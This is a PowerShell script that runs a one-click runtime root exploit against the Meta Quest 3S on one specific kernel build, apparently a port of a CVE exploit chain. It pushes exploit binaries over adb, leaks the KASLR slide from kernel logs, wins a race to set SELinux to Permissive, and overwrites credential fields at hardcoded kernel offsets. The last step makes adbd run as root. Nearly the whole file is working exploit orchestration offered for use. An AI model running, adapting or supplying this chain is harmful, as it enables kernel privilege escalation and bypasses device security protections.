<#
.SYNOPSIS
  One-click runtime root for a Meta Quest 3S (panther) on the g3da5 kernel.

.DESCRIPTION
  Port of Bingsu-Quest-3-Root (CVE-2026-143204) to the Quest 3S. It stages
  only local assets, leaks the KASLR slide, sleeps the display, wins the
  SELinux gate, starts the credential holder, runs the three-field fast
  chain (euid, securebits, cap_bset), releases the root payload, makes the
  stock adbd keep uid 0, and verifies `adb shell whoami` returns root.

  No partition is formatted, flashed, remounted or written. A reboot undoes
  the whole chain.

.PARAMETER Serial
  ADB serial. Defaults to $env:ANDROID_SERIAL, then auto-detects the single
  connected Quest 3S (ro.product.device == panther).

.PARAMETER Attempts
  Attempt budget per race field. Default 250.

.PARAMETER MaxCycles
  Number of boot cycles to try, including automatic recovery reboots after a
  panic/reboot or a partial credential chain. Default 4.

.PARAMETER KeepAwake
  Do not put the display to sleep during the race. Much slower and less
  reliable on Quest 3S.

.PARAMETER NoAutoReboot
  Never reboot the headset automatically. Any partial chain leaves the user
  to reboot manually before retrying.
#>
[CmdletBinding()]
param(
    [string]$Serial = $env:ANDROID_SERIAL,
    [ValidateRange(1, 1000)][int]$Attempts = 250,
    [ValidateRange(1, 20)][int]$MaxCycles = 4,
    [switch]$KeepAwake,
    [switch]$NoAutoReboot
)

$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

# Only one copy of this script should race at a time. Two races fighting over
# the same headset will almost always miss. The file handle is released when
# the script exits or the window is closed.
$lockPath = Join-Path $env:TEMP 'quest3s-root-oneclick.lock'
try {
    $script:RunLock = [IO.File]::Open(
        $lockPath, [IO.FileMode]::OpenOrCreate, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None
    )
} catch {
    Write-Host 'Another Quest 3S root run is already active. Close it before retrying.' -ForegroundColor Yellow
    exit 1
}

# Paths and the few device values that are tied to the Quest 3S kernel image.
$Repo = Split-Path -Parent $PSScriptRoot
$Tmp = '/data/local/tmp'
$DeviceKernel = '5.10.252-g3da587732ff5'
$MinBuild = [uint64]4183210024500610

# Base addresses for the Quest 3S (panther) image, before the boot KASLR slide.
# _ctype is used only to turn the leaked x28 into a slide. selinux_state and
# stub15 are the live targets after the slide is added.
$StaticCtype  = [Convert]::ToUInt64('ffffffc009edf1b8', 16)
$StaticSelinux = [Convert]::ToUInt64('ffffffc00a9431d8', 16)
$StaticStub   = [Convert]::ToUInt64('ffffffc00943ffc0', 16)
$MaxSlide     = [uint64]0x100000000000
$UuidPattern  = '^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$'

# Tracks whether this run put the display to sleep. If it did, wake it when
# the script finishes. If the display was already asleep, leave it alone.
$script:SleptByUs = $false

function Write-Step([string]$Text) {
    Write-Host ''
    Write-Host "== $Text ==" -ForegroundColor Cyan
}

# Prefer the bundled adb so the package works without an Android SDK install.
function Find-Adb {
    $candidates = @(
        (Join-Path $Repo 'bin\adb.exe'),
        'C:\Android\adb.exe',
        (Join-Path $env:LOCALAPPDATA 'Android\Sdk\platform-tools\adb.exe')
    )
    foreach ($candidate in $candidates) {
        if (Test-Path -LiteralPath $candidate) { return $candidate }
    }
    $cmd = Get-Command adb.exe -ErrorAction SilentlyContinue
    if ($cmd) { return $cmd.Source }
    throw 'adb.exe was not found in bin\, Android SDK, or PATH.'
}

$Adb = Find-Adb

# Run adb with the selected serial. With -AllowFailure the caller gets the
# output text even if adb returns a non-zero exit code. That is useful while
# the headset is rebooting or adbd is between restarts.
function Invoke-Adb {
    param(
        [Parameter(Mandatory)][string[]]$Arguments,
        [switch]$AllowFailure
    )
    $full = @()
    if ($script:Serial) { $full += @('-s', $script:Serial) }
    $full += $Arguments
    $previous = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    try {
        $output = & $Adb @full 2>&1
        $code = $LASTEXITCODE
    } finally {
        $ErrorActionPreference = $previous
    }
    $text = ($output | ForEach-Object { "$_" }) -join "`n"
    if ($code -ne 0 -and -not $AllowFailure) {
        throw "adb $($Arguments -join ' ') failed (rc=$code): $text"
    }
    return $text
}

# Small shell wrappers. Sh and ShSoft do not throw on adb errors, because a
# transient disconnect during a reboot is expected and the retry loops handle
# it. Callers check the returned text. Push-File still throws on real errors.
function Sh([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', $Command) -AllowFailure).Trim()
}

function ShSoft([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', $Command) -AllowFailure).Trim()
}

# If -Serial was not given, look through all online adb devices and pick the
# one whose product device is panther (Quest 3S). Refuse anything else.
function Resolve-AdbSerial {
    if ($Serial) { return $Serial }
    $lines = & $Adb devices 2>$null | Select-Object -Skip 1 |
        Where-Object { $_ -match '\sdevice(\s|$)' }
    $serials = @($lines | ForEach-Object { ($_ -split '\s+')[0] })
    if ($serials.Count -eq 0) {
        throw 'No ADB device is online. Connect the Quest 3S over USB, enable Developer Mode / USB debugging, then retry.'
    }
    $quest3s = @()
    foreach ($candidate in $serials) {
        $device = (& $Adb -s $candidate shell getprop ro.product.device 2>$null | Out-String).Trim()
        if ($device -eq 'panther') { $quest3s += $candidate }
    }
    if ($quest3s.Count -eq 1) { return $quest3s[0] }
    if ($quest3s.Count -gt 1) {
        throw ("Multiple Quest 3S devices are online. Pass -Serial <serial>. Found: " + ($quest3s -join ', '))
    }
    throw ("No Quest 3S (ro.product.device=panther) found. Online devices: " + ($serials -join ', ') +
        '. This port refuses non-Quest-3S hardware.')
}

function Push-File([string]$Local, [string]$Remote) {
    if (-not (Test-Path -LiteralPath $Local)) { throw "Missing local payload: $Local" }
    $size = (Get-Item -LiteralPath $Local).Length
    Write-Host ("  push {0} ({1:N0} bytes)" -f (Split-Path -Leaf $Local), $size)
    Invoke-Adb -Arguments @('push', $Local, $Remote) | Out-Null
}

# Format a 64-bit address as a 0x-prefixed 16-digit hex string for the device
# exploit binaries.
function Hex([uint64]$Value) {
    return ('0x{0:x16}' -f $Value)
}

# Read the boot id from the device. Returns an empty string if the device is
# offline, mid-reboot, or adb returns something that is not a UUID.
function Get-BootId {
    $raw = ShSoft 'cat /proc/sys/kernel/random/boot_id 2>/dev/null'
    if ($raw -match "($UuidPattern)") { return $Matches[1] }
    return ''
}

# Ask Android's power service whether the display is awake or asleep.
function Get-Wakefulness {
    $text = ShSoft 'dumpsys power | grep -m1 mWakefulness='
    if ($text -match 'mWakefulness=([A-Za-z]+)') { return $Matches[1] }
    return ''
}

# Put the display to sleep. The race is more reliable and faster with the
# screen off. Try KEYCODE_SLEEP first, then KEYCODE_POWER if it did not take.
function Sleep-Headset {
    $state = Get-Wakefulness
    if ($state -eq 'Asleep') {
        Write-Host '  Display is already asleep.'
        return
    }
    Write-Host '  Putting the display to sleep for the race...'
    ShSoft 'input keyevent 223' | Out-Null
    for ($i = 0; $i -lt 10; $i++) {
        Start-Sleep -Seconds 1
        if ((Get-Wakefulness) -eq 'Asleep') { break }
    }
    if ((Get-Wakefulness) -ne 'Asleep') {
        ShSoft 'input keyevent 26' | Out-Null
        Start-Sleep -Seconds 2
    }
    if ((Get-Wakefulness) -eq 'Asleep') {
        $script:SleptByUs = $true
        Write-Host '  Display asleep.' -ForegroundColor Green
    } else {
        Write-Host '  WARNING: display sleep not confirmed; racing awake (slower).' -ForegroundColor Yellow
    }
}

# Wake the display only if this run slept it, so an already-sleeping headset
# is left as it was.
function Wake-Headset {
    if (-not $script:SleptByUs) { return }
    $state = Get-Wakefulness
    if ($state -eq 'Asleep') {
        ShSoft 'input keyevent 224' | Out-Null
        Start-Sleep -Seconds 1
        if ((Get-Wakefulness) -ne 'Awake') {
            ShSoft 'input keyevent 26' | Out-Null
        }
    }
    $script:SleptByUs = $false
}

# Refuse to run on the wrong hardware or kernel. The static addresses in this
# script only match the Quest 3S panther image with this exact kernel. Build
# must be at least the build the port was verified on.
function Assert-Quest3S {
    $device = Sh 'getprop ro.product.device'
    if ($device -ne 'panther') {
        throw "Not a Quest 3S: ro.product.device='$device' (expected 'panther')."
    }
    $model = Sh 'getprop ro.product.model'
    $kernel = Sh 'uname -r'
    if ($kernel -ne $DeviceKernel) {
        throw "Unsupported kernel '$kernel'. This port is calibrated for Quest 3S kernel $DeviceKernel only."
    }
    $inc = Sh 'getprop ro.build.version.incremental'
    $buildNum = [uint64]0
    if (-not [uint64]::TryParse($inc, [ref]$buildNum)) {
        throw "Could not parse ro.build.version.incremental='$inc'."
    }
    if ($buildNum -lt $MinBuild) {
        throw "Unsupported Quest 3S build $inc; requires $MinBuild or newer."
    }
    return @{ Model = $model; Device = $device; Kernel = $kernel; Build = $inc }
}

# Stop before racing on a nearly empty battery. A shutdown in the middle of
# the chain only makes recovery harder.
function Assert-Battery {
    $text = Sh 'dumpsys battery | grep level'
    if ($text -match 'level:\s*(\d+)') {
        $level = [int]$Matches[1]
        if ($level -lt 10) { throw "Battery is critically low ($level%). Charge above 10% and retry." }
    }
}

# Wait until adb reports the device as online and the shell answers with a
# boot id. Returns the boot id, or '' on timeout.
function Wait-Device([int]$TimeoutSec = 300) {
    $deadline = (Get-Date).AddSeconds($TimeoutSec)
    while ((Get-Date) -lt $deadline) {
        $state = (Invoke-Adb -Arguments @('get-state') -AllowFailure).Trim()
        if ($state -eq 'device') {
            $boot = Get-BootId
            if ($boot) { return $boot }
        }
        Start-Sleep -Milliseconds 1000
    }
    return ''
}

# Reboot the headset and wait for a different boot id to show up. Used when
# the credential chain is in an unknown state or a previous holder is still
# alive, so the next attempt starts from a clean boot.
function Reboot-And-Wait([string]$OldBoot, [int]$TimeoutSec = 240) {
    Write-Host '  Rebooting the headset to clear any partially written credential...' -ForegroundColor Yellow
    Invoke-Adb -Arguments @('reboot') -AllowFailure | Out-Null
    Start-Sleep -Seconds 5
    $deadline = (Get-Date).AddSeconds($TimeoutSec)
    while ((Get-Date) -lt $deadline) {
        $boot = Get-BootId
        if ($boot -and $boot -ne $OldBoot) { return $boot }
        Start-Sleep -Seconds 2
    }
    return ''
}

# Push every binary and script needed on the device into /data/local/tmp and
# mark the executables and shell scripts runnable.
function Push-Assets {
    Write-Step 'Pushing local Quest 3S assets'
    $assets = [ordered]@{
        'q3s_uar_exp_er'      = Join-Path $Repo 'assets\q3s_uar_exp_er'
        'q3s_uar_exp_m16'     = Join-Path $Repo 'assets\q3s_uar_exp_m16'
        'q3s_bingsu_hold_fast'= Join-Path $Repo 'assets\q3s_bingsu_hold_fast'
        'q3s_filterprobe2'    = Join-Path $Repo 'assets\q3s_filterprobe2'
        'asuid'               = Join-Path $Repo 'assets\asuid'
        'q3s_rootd'           = Join-Path $Repo 'assets\q3s_rootd'
        'q3s_rootctl'         = Join-Path $Repo 'assets\q3s_rootctl'
        'q3s_adbprop'         = Join-Path $Repo 'assets\q3s_adbprop'
        'bingsu_gate.sh'      = Join-Path $PSScriptRoot 'bingsu_gate.sh'
        'bingsu_chain.sh'     = Join-Path $PSScriptRoot 'bingsu_chain.sh'
        'q3s_payload.sh'      = Join-Path $PSScriptRoot 'q3s_payload.sh'
        'q3s_cleanup.sh'      = Join-Path $PSScriptRoot 'q3s_cleanup.sh'
        'klogread.sh'         = Join-Path $PSScriptRoot 'klogread.sh'
    }
    foreach ($name in $assets.Keys) {
        Push-File -Local $assets[$name] -Remote "$Tmp/$name"
    }
    $chmodFiles = @(
        'q3s_uar_exp_er','q3s_uar_exp_m16','q3s_bingsu_hold_fast','q3s_filterprobe2',
        'asuid','q3s_rootd','q3s_rootctl','q3s_adbprop',
        'bingsu_gate.sh','bingsu_chain.sh','q3s_payload.sh','q3s_cleanup.sh','klogread.sh'
    ) | ForEach-Object { "$Tmp/$_" }
    Sh ('chmod 0755 ' + ($chmodFiles -join ' ')) | Out-Null
}

# Read the current boot id and an on-device status file in one adb call. The
# split on '---' keeps the two pieces separate even if the status file has
# multiple lines. If the device is offline, Boot comes back as an empty string.
function Get-BootAndStatus([string]$StatusPath) {
    $probe = ShSoft ("cat /proc/sys/kernel/random/boot_id 2>/dev/null; echo ---; cat $StatusPath 2>/dev/null")
    $parts = $probe -split '---', 2
    $boot = if ($parts.Count -gt 0) { $parts[0].Trim() } else { '' }
    $status = if ($parts.Count -gt 1) { $parts[1].Trim() } else { '' }
    if ($boot -notmatch $UuidPattern) { $boot = '' }
    return @{ Boot = $boot; Status = $status }
}

# Run the filter probe, then read x28 from the kernel log. The slide is
# leaked x28 minus _ctype. Only accept a 2 MiB aligned slide in a plausible
# range. Retry a few times because the warning can be delayed or missed.
function Get-KaslrSlide {
    for ($try = 1; $try -le 4; $try++) {
        Sh ('cd ' + $Tmp + '; ./q3s_filterprobe2 >/dev/null 2>&1') | Out-Null
        Start-Sleep -Seconds 2
        $klog = Sh ('sh ' + $Tmp + '/klogread.sh')
        $matches = [regex]::Matches($klog, 'x28:\s*([0-9a-fA-F]{12,16})')
        foreach ($m in $matches) {
            $live = [Convert]::ToUInt64($m.Groups[1].Value, 16)
            if ($live -lt $StaticCtype) { continue }
            $slide = $live - $StaticCtype
            if (($slide -band [uint64]0x1FFFFF) -ne 0) { continue }
            if ($slide -ge $MaxSlide) { continue }
            return @{ Live = $live; Slide = $slide }
        }
        Write-Host ("  leak attempt $try produced no usable x28: " + ($klog -replace "`n", ' | '))
        Start-Sleep -Seconds 1
    }
    return $null
}

# Launch the SELinux gate on the device with one exploit process per attempt.
# The gate script updates q3s_selinux.status as it goes. Poll that file and
# the boot id so a panic/reboot is noticed quickly. Returns 'ok', 'fail',
# 'reboot', or 'timeout'.
function Invoke-SelinuxGate([string]$Target, [string]$Dtor, [string]$Boot) {
    Sh ("cd $Tmp; rm -f q3s_selinux.status q3s_selinux.log q3s_selinux.out; " +
        "BINGSU_EXP=$Tmp/q3s_uar_exp_er BINGSU_EARLY_RETRY=300 " +
        "setsid sh ./bingsu_gate.sh $Target 1 $Dtor 1 selinux $Attempts " +
        "q3s_selinux.status q3s_selinux.log 250000 20000 4096 620 150 0 80 0 0 " +
        ">q3s_selinux.out 2>&1 </dev/null & echo gate_started") | Out-Null

    $deadline = (Get-Date).AddMinutes(20)
    $lost = 0
    $lastPrint = Get-Date
    while ((Get-Date) -lt $deadline) {
        $p = Get-BootAndStatus "$Tmp/q3s_selinux.status"
        if (-not $p.Boot) {
            $lost++
            if ($lost -ge 8) { return 'reboot' }
            Start-Sleep -Milliseconds 800
            continue
        }
        $lost = 0
        if ($p.Boot -ne $Boot) { return 'reboot' }
        if ($p.Status -match '^GATE_DONE ok') { return 'ok' }
        if ($p.Status -match '^GATE_DONE (fail|unexpected|oom|panic|timeout|unverified|holder)') {
            Write-Host ('  gate stopped: ' + ($p.Status -replace "`n", ' | '))
            return 'fail'
        }
        if (((Get-Date) - $lastPrint).TotalSeconds -ge 15) {
            $first = ($p.Status -split "`n" | Select-Object -First 1)
            Write-Host ("  gate status: " + $first)
            $lastPrint = Get-Date
        }
        Start-Sleep -Milliseconds 800
    }
    return 'timeout'
}

# Launch the three-field credential chain (euid, securebits, cap_bset) against
# the holder pid. The chain script touches bingsu_go itself once every field
# is verified, so there is no extra marker step here. Returns 'ok', 'fail',
# 'reboot', or 'timeout'.
function Invoke-Chain([string]$EuidTarget, [string]$SecTarget, [string]$CapTarget,
                       [string]$Dtor, [int]$HolderPid, [string]$Boot) {
    Sh ("cd $Tmp; rm -f chain.status chain.out g_euid.status g_euid.log g_sec.status g_sec.log g_cap.status g_cap.log; " +
        "BINGSU_EXP=$Tmp/q3s_uar_exp_m16 BINGSU_EARLY_RETRY=300 " +
        "setsid ./bingsu_chain.sh $EuidTarget $SecTarget $CapTarget $Dtor $HolderPid 30000 $Attempts " +
        ">chain.out 2>&1 </dev/null & echo chain_started") | Out-Null

    $deadline = (Get-Date).AddMinutes(20)
    $lost = 0
    $lastStatus = ''
    while ((Get-Date) -lt $deadline) {
        $p = Get-BootAndStatus "$Tmp/chain.status"
        if (-not $p.Boot) {
            $lost++
            if ($lost -ge 8) { return 'reboot' }
            Start-Sleep -Milliseconds 800
            continue
        }
        $lost = 0
        if ($p.Boot -ne $Boot) { return 'reboot' }
        if ($p.Status -and $p.Status -ne $lastStatus) {
            $lastLine = ($p.Status -split "`n" | Select-Object -Last 1)
            Write-Host ("  chain: " + $lastLine)
            $lastStatus = $p.Status
        }
        if ($p.Status -match 'CHAIN_ALL_OK') { return 'ok' }
        if ($p.Status -match 'ABORT|GATE_DONE (fail|unexpected|oom|panic|timeout|unverified|holder)') {
            return 'fail'
        }
        Start-Sleep -Milliseconds 800
    }
    return 'timeout'
}

# Wait for the payload to restart adbd and for the host to reconnect.
# Successful verification is `adb shell whoami` returning root, or `id`
# containing uid=0(root). The proof log is only read for display.
function Wait-RootAdb([string]$Boot, [int]$TimeoutSec = 180) {
    $deadline = (Get-Date).AddSeconds($TimeoutSec)
    $lastReconnect = Get-Date
    $who = ''
    $id = ''
    $proof = ''
    while ((Get-Date) -lt $deadline) {
        $state = (Invoke-Adb -Arguments @('get-state') -AllowFailure).Trim()
        if ($state -ne 'device') {
            if (((Get-Date) - $lastReconnect).TotalSeconds -ge 10) {
                Invoke-Adb -Arguments @('reconnect') -AllowFailure | Out-Null
                $lastReconnect = Get-Date
            }
            Start-Sleep -Milliseconds 800
            continue
        }
        $currentBoot = Get-BootId
        if ($currentBoot -and $currentBoot -ne $Boot) {
            return @{ Ok = $false; Rebooted = $true; Who = $who; Id = $id; Proof = $proof }
        }
        $who = ShSoft 'whoami'
        $id = ShSoft 'id'
        $proof = ShSoft ('cat ' + $Tmp + '/q3s_root_proof.log 2>/dev/null')
        if ($who -match '^root$' -or $id -match 'uid=0\(root\)') {
            return @{ Ok = $true; Rebooted = $false; Who = $who; Id = $id; Proof = $proof }
        }
        Start-Sleep -Milliseconds 800
    }
    return @{ Ok = $false; Rebooted = $false; Who = $who; Id = $id; Proof = $proof }
}

# ---------------------------------------------------------------------------
# Main flow
# ---------------------------------------------------------------------------
try {
    # Pick the device and make sure it is actually a supported Quest 3S.
    Write-Step 'Selecting the Quest 3S'
    $Serial = Resolve-AdbSerial
    $script:Serial = $Serial
    $state = Invoke-Adb -Arguments @('get-state')
    if ($state -notmatch 'device') { throw "ADB device $Serial is not online: $state" }

    $info = Assert-Quest3S
    Write-Host ("  {0} - {1} - kernel {2} - build {3}" -f $info.Model, $info.Device, $info.Kernel, $info.Build)
    Write-Host ("  serial {0} - boot {1}" -f $Serial, (Get-BootId))
    Assert-Battery

    # Nothing to do if adb shell is already root on this boot.
    $initialId = Sh 'id'
    if ($initialId -match 'uid=0\(root\)') {
        Write-Host ''
        Write-Host "adb shell is already root: $initialId" -ForegroundColor Green
        exit 0
    }

    # If a previous run already left rootd up, try to finish adbd root first.
    $rootdSock = ShSoft ('test -S ' + $Tmp + '/q3s_rootd.sock && echo yes')
    if ($rootdSock -match 'yes') {
        Write-Step 'Existing rootd socket found; re-running the adbd root payload'
        ShSoft ("$Tmp/q3s_rootctl 'sh $Tmp/q3s_payload.sh fast'") | Out-Null
        $oldBoot = Get-BootId
        $rootCheck = Wait-RootAdb -Boot $oldBoot -TimeoutSec 60
        if ($rootCheck.Ok) {
            Write-Host ''
            Write-Host ("whoami: " + $rootCheck.Who) -ForegroundColor Green
            Write-Host ("id:     " + ($rootCheck.Id -replace "`n", ' | '))
            Write-Host 'SUCCESS: adb shell is uid 0 on the running boot.' -ForegroundColor Green
            exit 0
        }
    }

    Push-Assets

    # Each cycle is one boot. A cycle can end in success, a normal retry, or
    # a panic/reboot. Panics and partial chains burn a cycle.
    $success = $false
    for ($cycle = 1; $cycle -le $MaxCycles -and -not $success; $cycle++) {
        Write-Step ("Cycle $cycle/$MaxCycles")
        $boot = Wait-Device -TimeoutSec 300
        if (-not $boot) { throw 'Headset did not come back on ADB.' }

        $info = Assert-Quest3S
        Assert-Battery

        # A live holder from an earlier interrupted run must never be raced
        # again on the same boot: the credential subtract is not idempotent.
        # Reboot to get a clean boot unless the caller disabled auto reboot.
        $liveHolder = ShSoft "ps -A -o PID,NAME,ARGS 2>/dev/null | grep 'q3s_bingsu_hold' | grep -v grep"
        if ($liveHolder) {
            if ($NoAutoReboot) {
                throw 'A credential holder from an earlier run is still alive. Reboot the headset before retrying.'
            }
            Write-Host '  Live credential holder from an earlier run found.' -ForegroundColor Yellow
            $newBoot = Reboot-And-Wait -OldBoot $boot -TimeoutSec 240
            if (-not $newBoot) { throw 'Headset did not return after recovery reboot.' }
            continue
        }

        # Stop stale racers/gates and clear old status files. This runs only
        # after confirming there is no live holder.
        Sh ('sh ' + $Tmp + '/q3s_cleanup.sh') | Out-Null
        Sh ("rm -f $Tmp/q3s_selinux.status $Tmp/q3s_selinux.log $Tmp/q3s_selinux.out " +
            "$Tmp/chain.status $Tmp/chain.out $Tmp/g_*.status $Tmp/g_*.log " +
            "$Tmp/bingsu_go $Tmp/bingsu_hold.log $Tmp/bingsu_securebits $Tmp/q3s_root_proof.log") | Out-Null

        # Wait for boot to settle before racing.
        $up = 0.0
        try { $up = [double]((Sh 'cat /proc/uptime') -split ' ')[0] } catch { $up = 0.0 }
        while ($up -lt 85.0) {
            $wait = [Math]::Min(10.0, [Math]::Max(1.0, 85.0 - $up))
            Start-Sleep -Seconds ([int][Math]::Ceiling($wait))
            $raw = ShSoft 'cat /proc/uptime'
            if ($raw -match '^([0-9.]+)') { $up = [double]$Matches[1] } else { $up += 2 }
            $b2 = Get-BootId
            if ($b2 -and $b2 -ne $boot) { break }
        }
        $boot = Get-BootId
        if (-not $boot) { continue }
        $enforce = Sh 'getenforce'
        Write-Host ("  boot {0} uptime {1:n0}s selinux {2}" -f $boot, $up, $enforce)

        # Sleep the display for the race. The gate is much faster when the
        # panel is off. -KeepAwake skips this for people who want to watch.
        if (-not $KeepAwake) { Sleep-Headset }

        # Step 1: leak the slide and flip SELinux to Permissive if needed.
        # Steps 2 to 4 happen in the next blocks: start holder, run chain,
        # release payload.
        $dtor = $null
        if ($enforce -ne 'Permissive') {
            Write-Step 'Leaking KASLR slide'
            $leak = Get-KaslrSlide
            if (-not $leak) {
                Write-Host '  Could not obtain a valid KASLR leak this cycle.' -ForegroundColor Yellow
                continue
            }
            $slide = $leak.Slide
            $selinuxTarget = $StaticSelinux + $slide
            $stubLive = $StaticStub + $slide
            $dtor = Hex $stubLive
            Write-Host ("  x28={0} slide={1}" -f (Hex $leak.Live), (Hex $slide))
            Write-Host ("  selinux={0} dtor={1}" -f (Hex $selinuxTarget), $dtor)

            Write-Step "Winning SELinux gate (up to $Attempts attempts, display asleep)"
            $gate = Invoke-SelinuxGate -Target (Hex $selinuxTarget) -Dtor $dtor -Boot $boot
            $enforce = ShSoft 'getenforce'
            Write-Host ("  gate result={0} selinux={1}" -f $gate, $enforce)
            if ($gate -eq 'reboot') {
                Write-Host '  Headset rebooted during the gate; retrying on the new boot.'
                Start-Sleep -Seconds 5
                continue
            }
            if ($gate -ne 'ok' -or $enforce -ne 'Permissive') {
                Write-Host '  SELinux gate did not land this cycle.' -ForegroundColor Yellow
                continue
            }
        } else {
            Write-Host '  SELinux already Permissive; skipping the gate.'
        }

        if (-not $dtor) {
            # If SELinux was already Permissive (re-root after a previous run),
            # we still need the live stub destructor address for the chain.
            Write-Step 'Leaking KASLR slide for the credential chain'
            $leak = Get-KaslrSlide
            if (-not $leak) {
                Write-Host '  Could not obtain a valid KASLR leak this cycle.' -ForegroundColor Yellow
                continue
            }
            $stubLive = $StaticStub + $leak.Slide
            $dtor = Hex $stubLive
            Write-Host ("  x28={0} slide={1} dtor={2}" -f (Hex $leak.Live), (Hex $leak.Slide), $dtor)
        }

        # Step 2: start the holder. It leaks its own cred and prints
        # BINGSU_CRED. Keep the process alive until the chain finishes.
        Write-Step 'Starting credential holder'
        Sh ("cd $Tmp; rm -f bingsu_go bingsu_hold.log bingsu_securebits; " +
            "nohup ./q3s_bingsu_hold_fast 219 $Tmp/bingsu_go $Tmp/q3s_payload.sh fast " +
            "> bingsu_hold.log 2>&1 </dev/null & echo started") | Out-Null

        $cred = [uint64]0
        $holderPid = 0
        $deadline = (Get-Date).AddSeconds(60)
        while ((Get-Date) -lt $deadline) {
            Start-Sleep -Seconds 1
            $hl = ShSoft ('cat ' + $Tmp + '/bingsu_hold.log 2>/dev/null')
            if ($hl -match 'BINGSU_LEAK_FAIL') {
                Write-Host ('  holder leak failed: ' + ($hl -replace "`n", ' | ')) -ForegroundColor Yellow
                break
            }
            if ($hl -match 'BINGSU_CRED=0x([0-9a-fA-F]+)\s+site=0x[0-9a-fA-F]+\s+pid=(\d+)') {
                $cred = [Convert]::ToUInt64($Matches[1], 16)
                $holderPid = [int]$Matches[2]
                break
            }
            $b2 = Get-BootId
            if (-not $b2 -or $b2 -ne $boot) { break }
        }
        if ($cred -eq [uint64]0 -or $holderPid -le 0) {
            Write-Host '  Holder did not produce a usable cred this cycle.' -ForegroundColor Yellow
            continue
        }
        if ($cred -lt [Convert]::ToUInt64('ffff000000000000', 16)) {
            Write-Host ("  Holder returned an implausible cred: " + (Hex $cred)) -ForegroundColor Yellow
            $hStatus = ShSoft ("cat /proc/$holderPid/status 2>/dev/null")
            if ($NoAutoReboot) { throw "Holder pid=$holderPid could not be trusted; reboot before retrying." }
            $newBoot = Reboot-And-Wait -OldBoot $boot -TimeoutSec 240
            if (-not $newBoot) { throw 'Headset did not return after recovery reboot.' }
            continue
        }
        Write-Host ("  holder pid={0} cred={1}" -f $holderPid, (Hex $cred))

        $euidT = $cred + [uint64]0x14
        $secT  = $cred + [uint64]0x24
        $capT  = $cred + [uint64]0x40

        # Step 3: run euid, securebits and cap_bset gates against this cred.
        Write-Step "Running three-field credential chain (up to $Attempts attempts per field)"
        $chain = Invoke-Chain -EuidTarget (Hex $euidT) -SecTarget (Hex $secT) -CapTarget (Hex $capT) `
                              -Dtor $dtor -HolderPid $holderPid -Boot $boot
        Write-Host ("  chain result: $chain")
        if ($chain -eq 'reboot') {
            Write-Host '  Headset rebooted during the chain; retrying on the new boot.'
            Start-Sleep -Seconds 5
            continue
        }
        if ($chain -ne 'ok') {
            Write-Host '  Credential chain did not complete.' -ForegroundColor Yellow
            if ($NoAutoReboot) {
                throw 'Credential chain incomplete. Reboot the headset before retrying so no field is subtracted twice.'
            }
            $newBoot = Reboot-And-Wait -OldBoot $boot -TimeoutSec 240
            if (-not $newBoot) { throw 'Headset did not return after recovery reboot.' }
            continue
        }
        Write-Host '  CHAIN_ALL_OK - holder released through asuid 0.' -ForegroundColor Green

        # Step 4: the chain touched bingsu_go, so the holder has exec'd the
        # payload as uid 0. Wait for adbd to restart and for whoami to say
        # root. adbd going away during this window is expected.
        Write-Step 'Waiting for root payload and root adbd'
        $rootCheck = Wait-RootAdb -Boot $boot -TimeoutSec 120
        if (-not $rootCheck.Ok -and -not $rootCheck.Rebooted) {
            # Rootd may still be reachable through the shell even if adbd did
            # not restart as root; re-run the payload through it once.
            $sock = ShSoft ('test -S ' + $Tmp + '/q3s_rootd.sock && echo yes')
            if ($sock -match 'yes') {
                Write-Host '  rootd is up; re-running the adbd root payload through rootd...'
                ShSoft ("$Tmp/q3s_rootctl 'sh $Tmp/q3s_payload.sh fast'") | Out-Null
                Start-Sleep -Seconds 2
                $rootCheck = Wait-RootAdb -Boot $boot -TimeoutSec 90
            }
        }
        if ($rootCheck.Ok) {
            $success = $true
            Write-Host ''
            Write-Host ('whoami: ' + $rootCheck.Who) -ForegroundColor Green
            Write-Host ('id:     ' + ($rootCheck.Id -replace "`n", ' | '))
            if ($rootCheck.Proof) {
                Write-Host '--- /data/local/tmp/q3s_root_proof.log ---'
                Write-Host $rootCheck.Proof
            }
            $rootd = ShSoft 'ps -A | grep q3s_rootd | grep -v grep'
            if ($rootd) { Write-Host ('rootd: ' + ($rootd -replace "`n", ' | ')) }
            $enforceFinal = ShSoft 'getenforce'
            Write-Host ("selinux={0}" -f $enforceFinal)
            break
        }

        if ($rootCheck.Rebooted) {
            Write-Host '  Headset rebooted before root verification; retrying.'
            continue
        }
        Write-Host ('  Root verification failed. whoami=' + $rootCheck.Who + ' id=' + ($rootCheck.Id -replace "`n", ' | '))
        Write-Host ('  payload log: ' + ($rootCheck.Proof -replace "`n", ' | '))
        if ($NoAutoReboot) {
            throw 'Root payload ran but adb shell is not root. Reboot the headset before retrying.'
        }
        $newBoot = Reboot-And-Wait -OldBoot $boot -TimeoutSec 240
        if (-not $newBoot) { throw 'Headset did not return after recovery reboot.' }
    }

    if (-not $success) {
        throw 'Root chain did not succeed within the configured cycle budget.'
    }

    if ($script:SleptByUs) {
        Wake-Headset
        Write-Host 'Display woken.'
    }
    Write-Host ''
    Write-Host 'SUCCESS: adb shell is uid 0 (root) on the current boot.' -ForegroundColor Green
    Write-Host 'Run: adb shell whoami'
    Write-Host 'No partition was written; a reboot removes root.'
    exit 0
} catch {
    Write-Host ''
    Write-Host "FAILED: $($_.Exception.Message)" -ForegroundColor Red
    try { if ($script:SleptByUs) { Wake-Headset } } catch {}
    exit 1
}
